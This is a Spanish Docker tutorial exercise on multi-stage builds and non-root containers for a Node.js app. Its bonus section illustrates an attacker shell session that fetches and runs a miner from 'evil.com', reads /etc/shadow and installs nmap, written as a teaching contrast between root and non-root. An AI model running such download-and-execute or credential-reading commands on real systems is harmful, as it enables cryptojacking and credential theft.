# Ejercicio 6: Multi-Stage Builds y Non-Root User

## Objetivo
Crear imágenes profesionales: mínimas y seguras.

## Dos Conceptos Clave

### 1. Multi-Stage Build
Permite usar una etapa para compilar/instalar y otra para ejecutar.
Resultado: imagen final mucho más pequeña.

### 2. Non-Root User
Por defecto, los contenedores corren como `root`.
En producción, esto es un riesgo de seguridad.

## Archivos del ejercicio

```
ejercicio-6/
├── package.json
├── index.js           # App que muestra UID/GID
├── Dockerfile         # ✅ Multi-stage + Non-root + Healthcheck
└── Dockerfile.simple  # ❌ Versión básica para comparar
```

## Comparación de Imágenes


```aiignore
npm i
```
### Dockerfile Simple (básico)

```bash
docker build -f Dockerfile.simple -t ejercicio-6-simple .
```

### Dockerfile Multi-Stage (optimizado)

```bash
docker build -t ejercicio-6-pro .
```

### Ver la diferencia de tamaño

```bash
docker images | grep ejercicio-6
```

Típicamente:
- `ejercicio-6-simple`: ~180 MB
- `ejercicio-6-pro`: ~120 MB

## El Dockerfile Explicado

```dockerfile
# Etapa 1: Builder (para instalar dependencias)
FROM node:20-alpine AS builder
WORKDIR /app
COPY package*.json ./
RUN npm ci --only=production

# Etapa 2: Imagen final (solo lo necesario)
FROM node:20-alpine
WORKDIR /app

# Crear usuario no-root
RUN addgroup -g 1001 -S nodejs && \
    adduser -S nodejs -u 1001 -G nodejs

# Copiar SOLO node_modules de la etapa builder
COPY --from=builder --chown=nodejs:nodejs /app/node_modules ./node_modules
COPY --chown=nodejs:nodejs . .

# Cambiar a usuario no-root
USER nodejs

EXPOSE 3000

HEALTHCHECK --interval=30s --timeout=3s --start-period=5s --retries=3 \
  CMD wget --no-verbose --tries=1 --spider http://localhost:3000/health || exit 1

CMD ["node", "index.js"]
```

## Ejecutar y Verificar

### Como root (versión simple)

```bash
docker run -d -p 3000:3000 --name app-simple ejercicio-6-simple

# Verificar usuario
docker exec app-simple id
# uid=0(root) gid=0(root)

# Ver tamaño
docker ps -s
```

### Como nodejs (versión pro)

```bash
docker run -d -p 3001:3000 --name app-pro ejercicio-6-pro

# Verificar usuario
docker exec app-pro id
# uid=1001(nodejs) gid=1001(nodejs)

# Ver en la respuesta
curl http://localhost:3001
# {"user": 1001, "group": 1001}
```

## Verificar Healthcheck

```bash
docker ps
# STATUS: Up 10 seconds (healthy)
```

## Beneficios de Non-Root

| Aspecto | Root | Non-Root |
|---------|------|----------|
| Seguro | ❌ Acceso total | ✅ Acceso limitado |
| Cumplimiento | ❌ Falla auditorías | ✅ Cumple estándares |
| Best practice | ❌ | ✅ |

## Beneficios de Multi-Stage

| Aspecto | Single Stage | Multi-Stage |
|---------|--------------|-------------|
| Tamaño | Grande | Pequeño |
| Herramientas build | Incluidas | Eliminadas |
| Ataque superficie | Mayor | Menor |

## Limpieza

```bash
docker rm -f app-simple app-pro
docker rmi ejercicio-6-simple ejercicio-6-pro
```

## Lecciones clave

1. ✅ Siempre usa multi-stage para producción
2. ✅ Nunca ejecutes como root en producción
3. ✅ Combina con HEALTHCHECK para monitoreo
4. ✅ Usa `npm ci --only=production` para imágenes más pequeñas

## BONUS: Ejemplo de Exploit: Root vs Non-Root

Imaginá que tu app usa **Sharp** para procesar imágenes y tiene una vulnerabilidad de ejecución remota (RCE):

```javascript
// Endpoint vulnerable
app.post('/upload', (req, res) => {
  sharp(req.body.image)  // 💥 RCE permite ejecutar código arbitrario
    .resize(300)
    .toFile('output.jpg');
});
```

### Si corre como ROOT

El atacante obtiene shell con privilegios totales:

```bash
$ whoami
root

$ apk add --no-cache nmap
# Instala herramientas de ataque

$ wget http://evil.com/miner -O /tmp/miner
$ chmod +x /tmp/miner && /tmp/miner
# Corre crypto miner

$ cat /etc/shadow
# Lee archivos sensibles
```

### Si corre como nodejs (Non-Root)

```bash
$ whoami
nodejs

$ apk add nmap
ERROR: Unable to lock database: Permission denied

$ cat /etc/shadow
Permission denied

$ wget http://evil.com/miner -O /usr/local/bin/
Permission denied
# No puede instalar malware persistente
```

### Comparación de Impacto

| Capacidad | Root | Non-Root |
|-----------|------|----------|
| Instalar malware | ✅ | ❌ |
| Modificar sistema | ✅ | ❌ |
| Leer archivos sensibles | ✅ | ❌ |
| Escapar al host (container escape) | ✅ Fácil | ❌ Difícil |
| Daño máximo | Contenedor + host potencial | Solo archivos de la app |

**Conclusión**: Si tu app no necesita ser root (99% no lo necesita), **nunca** corras como root.
